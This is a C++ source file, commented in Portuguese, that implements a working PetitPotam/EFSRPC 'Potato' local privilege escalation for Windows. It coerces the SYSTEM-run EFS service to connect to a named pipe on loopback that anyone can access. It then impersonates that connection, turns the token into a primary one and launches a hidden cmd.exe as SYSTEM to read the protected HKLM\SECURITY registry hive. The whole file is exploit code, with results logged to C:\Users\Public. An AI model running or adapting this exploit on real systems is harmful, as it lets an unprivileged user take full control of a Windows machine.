// language: C++, file: efs_probe.cpp, target: Windows x64 (MSVC/cl)
// Fallback de coercao do Potato via EFSRPC (PetitPotam): pede ao servico EFS
// (SYSTEM) para abrir um caminho UNC que aponta para o nosso named pipe no
// loopback. O servico conecta como SYSTEM; impersonamos e aplicamos o token.
#include <windows.h>
#include <rpc.h>
#include <rpcndr.h>
#include <sddl.h>

#include <cstdio>
#include <cstring>
#include <string>

#include "ms-efsrpc.h"

#pragma comment(lib, "rpcrt4.lib")
#pragma comment(lib, "advapi32.lib")

extern "C" void* __RPC_USER MIDL_user_allocate(size_t n) { return malloc(n); }
extern "C" void __RPC_USER MIDL_user_free(void* p) { free(p); }

namespace {

volatile LONG g_conectou = 0;
HANDLE g_pipe = INVALID_HANDLE_VALUE;
HANDLE g_evento = INVALID_HANDLE_VALUE;
std::wstring g_nome_pipe;
std::wstring g_saida = L"C:\\Users\\Public\\2p_efs.json";

std::wstring user_do_token(HANDLE token) {
    BYTE buffer[512] = {};
    DWORD tam = 0;
    if (!GetTokenInformation(token, TokenUser, buffer, sizeof(buffer), &tam)) return L"?";
    auto* user = reinterpret_cast<TOKEN_USER*>(buffer);
    LPWSTR texto = nullptr;
    if (!ConvertSidToStringSidW(user->User.Sid, &texto)) return L"?";
    std::wstring out(texto);
    LocalFree(texto);
    return out;
}

std::wstring integridade_do_token(HANDLE token) {
    BYTE buffer[256] = {};
    DWORD tam = 0;
    if (!GetTokenInformation(token, TokenIntegrityLevel, buffer, sizeof(buffer), &tam))
        return L"?";
    auto* il = reinterpret_cast<TOKEN_MANDATORY_LABEL*>(buffer);
    const DWORD sub = *GetSidSubAuthority(
        il->Label.Sid, static_cast<DWORD>(*GetSidSubAuthorityCount(il->Label.Sid) - 1));
    wchar_t texto[32] = {};
    wsprintfW(texto, L"S-1-16-%lu", sub);
    return texto;
}

std::string narrow(const std::wstring& texto) {
    if (texto.empty()) return {};
    const int n = WideCharToMultiByte(CP_UTF8, 0, texto.c_str(), -1, nullptr, 0, nullptr,
                                      nullptr);
    std::string out(static_cast<size_t>(n - 1), 0);
    WideCharToMultiByte(CP_UTF8, 0, texto.c_str(), -1, &out[0], n, nullptr, nullptr);
    return out;
}

void escrever_log(const char* texto) {
    HANDLE f = CreateFileW(L"C:\\Users\\Public\\2p_efs_rpc.txt", FILE_APPEND_DATA,
                           FILE_SHARE_READ, nullptr, OPEN_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) return;
    DWORD w = 0; WriteFile(f, texto, (DWORD)strlen(texto), &w, nullptr);
    WriteFile(f, "\n", 1, &w, nullptr); CloseHandle(f);
}

void escrever_json(const std::string& texto) {
    HANDLE f = CreateFileW(g_saida.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) return;
    DWORD w = 0;
    WriteFile(f, texto.data(), static_cast<DWORD>(texto.size()), &w, nullptr);
    CloseHandle(f);
}

DWORD WINAPI disparar_efs(LPVOID) {
    static wchar_t alvo[400] = {};
    wsprintfW(alvo, L"\\\\127.0.0.1\\pipe\\%s", g_nome_pipe.c_str());
    const wchar_t* endpoints[] = {L"\\pipe\\lsarpc", L"\\pipe\\efsrpc"};
    for (const wchar_t* ep : endpoints) {
        RPC_WSTR binding_texto = nullptr;
        if (RpcStringBindingComposeW(
                nullptr, reinterpret_cast<RPC_WSTR>(const_cast<wchar_t*>(L"ncacn_np")),
                reinterpret_cast<RPC_WSTR>(const_cast<wchar_t*>(L"\\\\127.0.0.1")),
                reinterpret_cast<RPC_WSTR>(const_cast<wchar_t*>(ep)), nullptr,
                &binding_texto) != RPC_S_OK) {
            escrever_log("compose falhou");
            continue;
        }
        handle_t binding = nullptr;
        if (RpcBindingFromStringBindingW(binding_texto, &binding) != RPC_S_OK) {
            RpcStringFreeW(&binding_texto);
            escrever_log("bind falhou");
            continue;
        }
        RpcStringFreeW(&binding_texto);
        RPC_SECURITY_QOS qos{};
        qos.Version = RPC_C_SECURITY_QOS_VERSION;
        qos.Capabilities = RPC_C_QOS_CAPABILITIES_MUTUAL_AUTH;
        qos.IdentityTracking = RPC_C_QOS_IDENTITY_DYNAMIC;
        qos.ImpersonationType = RPC_C_IMP_LEVEL_IMPERSONATE;
        RpcBindingSetAuthInfoExW(binding, nullptr, RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
                                 RPC_C_AUTHN_WINNT, nullptr, RPC_C_AUTHZ_NAME, &qos);
        __try {
            EFS_RPC_HANDLE ctx = nullptr;
            const long st = EfsRpcOpenFileRaw(binding, alvo, &ctx, 0);
            char linha[128] = {};
            wsprintfA(linha, "ep=%ls st=0x%08lx", ep, (unsigned long)st);
            escrever_log(linha);
        } __except (EXCEPTION_EXECUTE_HANDLER) {
            char linha[128] = {};
            wsprintfA(linha, "ep=%ls exc=0x%08lx", ep,
                      (unsigned long)GetExceptionCode());
            escrever_log(linha);
        }
        RpcBindingFree(&binding);
    }
    return 0;
}
}  // namespace

int wmain(int argc, wchar_t** argv) {
    setvbuf(stdout, nullptr, _IONBF, 0);
    if (argc > 1 && argv[1] && argv[1][0]) g_saida = argv[1];

    UUID uuid{};
    UuidCreate(&uuid);
    RPC_WSTR texto = nullptr;
    UuidToStringW(&uuid, &texto);
    g_nome_pipe = reinterpret_cast<wchar_t*>(texto);
    RpcStringFreeW(&texto);

    const std::wstring caminho = L"\\\\.\\pipe\\" + g_nome_pipe;
    SECURITY_ATTRIBUTES sa{};
    sa.nLength = sizeof(sa);
    ConvertStringSecurityDescriptorToSecurityDescriptorW(L"D:(A;;GA;;;WD)", SDDL_REVISION_1,
                                                         &sa.lpSecurityDescriptor, nullptr);
    g_pipe = CreateNamedPipeW(caminho.c_str(), PIPE_ACCESS_DUPLEX | FILE_FLAG_OVERLAPPED,
                              PIPE_TYPE_BYTE | PIPE_WAIT, 10, 2048, 2048, 0, &sa);
    if (g_pipe == INVALID_HANDLE_VALUE) {
        const std::string erro = "{\"ok\":false,\"erro\":\"pipe\",\"gle\":" +
                                 std::to_string(GetLastError()) + "}";
        escrever_json(erro);
        std::printf("%s\n", erro.c_str());
        return 1;
    }
    g_evento = CreateEventW(nullptr, TRUE, FALSE, nullptr);
    OVERLAPPED ol{};
    ol.hEvent = g_evento;
    ConnectNamedPipe(g_pipe, &ol);
    const DWORD erro_connect = GetLastError();
    HANDLE thread = CreateThread(nullptr, 0, disparar_efs, nullptr, 0, nullptr);

    bool conectou = erro_connect == ERROR_PIPE_CONNECTED;
    if (!conectou) {
        if (WaitForSingleObject(g_evento, 8000) == WAIT_OBJECT_0) {
            DWORD bytes = 0;
            GetOverlappedResult(g_pipe, &ol, &bytes, FALSE);
            conectou = true;
        } else {
            CancelIoEx(g_pipe, &ol);
        }
    }

    HANDLE token = nullptr;
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token);
    const std::wstring user_antes = token ? user_do_token(token) : L"?";
    const std::wstring il_antes = token ? integridade_do_token(token) : L"?";
    if (token) CloseHandle(token);
    HKEY seg = nullptr;
    const bool sam_antes =
        RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SECURITY\\Policy\\PolAdtEv", 0, KEY_READ,
                      &seg) == ERROR_SUCCESS;
    if (seg) RegCloseKey(seg);

    bool impersonou = false;
    std::wstring user_depois = L"?", il_depois = L"?";
    bool sam_depois = false;
    if (conectou) {
        char lixo[256] = {};
        DWORD lidos = 0;
        ReadFile(g_pipe, lixo, sizeof(lixo), &lidos, nullptr);
        if (ImpersonateNamedPipeClient(g_pipe)) {
            impersonou = true;
            HANDLE tt = nullptr;
            if (OpenThreadToken(GetCurrentThread(), TOKEN_QUERY | TOKEN_DUPLICATE, FALSE,
                                &tt)) {
                user_depois = user_do_token(tt);
                il_depois = integridade_do_token(tt);
                HANDLE prim = nullptr;
                if (DuplicateTokenEx(tt, MAXIMUM_ALLOWED, nullptr, SecurityImpersonation,
                                     TokenPrimary, &prim)) {
                    wchar_t cmd[512] = {};
                    wsprintfW(cmd,
                              L"cmd.exe /c whoami /user > C:\\Users\\Public\\2p_efs_child.txt & "
                              L"reg query HKLM\\SECURITY\\Policy\\PolAdtEv >> "
                              L"C:\\Users\\Public\\2p_efs_child.txt 2>&1");
                    STARTUPINFOW si{};
                    si.cb = sizeof(si);
                    si.dwFlags = STARTF_USESHOWWINDOW;
                    si.wShowWindow = SW_HIDE;
                    PROCESS_INFORMATION pi{};
                    if (CreateProcessWithTokenW(prim, LOGON_WITH_PROFILE, nullptr, cmd,
                                                CREATE_NO_WINDOW, nullptr, nullptr, &si,
                                                &pi)) {
                        WaitForSingleObject(pi.hProcess, 10000);
                        CloseHandle(pi.hThread);
                        CloseHandle(pi.hProcess);
                    }
                    CloseHandle(prim);
                }
                CloseHandle(tt);
            }
            RevertToSelf();
        }
    }
    HANDLE f = CreateFileW(L"C:\\Users\\Public\\2p_efs_child.txt", GENERIC_READ,
                           FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
    if (f != INVALID_HANDLE_VALUE) {
        char buffer[2048] = {};
        DWORD lidos = 0;
        ReadFile(f, buffer, sizeof(buffer) - 1, &lidos, nullptr);
        CloseHandle(f);
        sam_depois = std::strstr(buffer, "PolAdtEv") && !std::strstr(buffer, "ERRO") &&
                     !std::strstr(buffer, "ERROR");
    }

    std::string json = "{\"ok\":true,\"antes\":{\"user\":\"" + narrow(user_antes) +
                       "\",\"integridade\":\"" + narrow(il_antes) + "\",\"sam\":" +
                       (sam_antes ? "true" : "false") + "},\"pipe\":\"" +
                       narrow(g_nome_pipe) + "\",\"conectou\":" +
                       (conectou ? "true" : "false") + ",\"depois\":{\"impersonou\":" +
                       (impersonou ? "true" : "false") + ",\"user\":\"" +
                       narrow(user_depois) + "\",\"integridade\":\"" + narrow(il_depois) +
                       "\",\"system\":" + (user_depois == L"S-1-5-18" ? "true" : "false") +
                       ",\"sam\":" + (sam_depois ? "true" : "false") + "}}";
    escrever_json(json);
    std::printf("%s\n", json.c_str());
    if (thread) CloseHandle(thread);
    return 0;
}
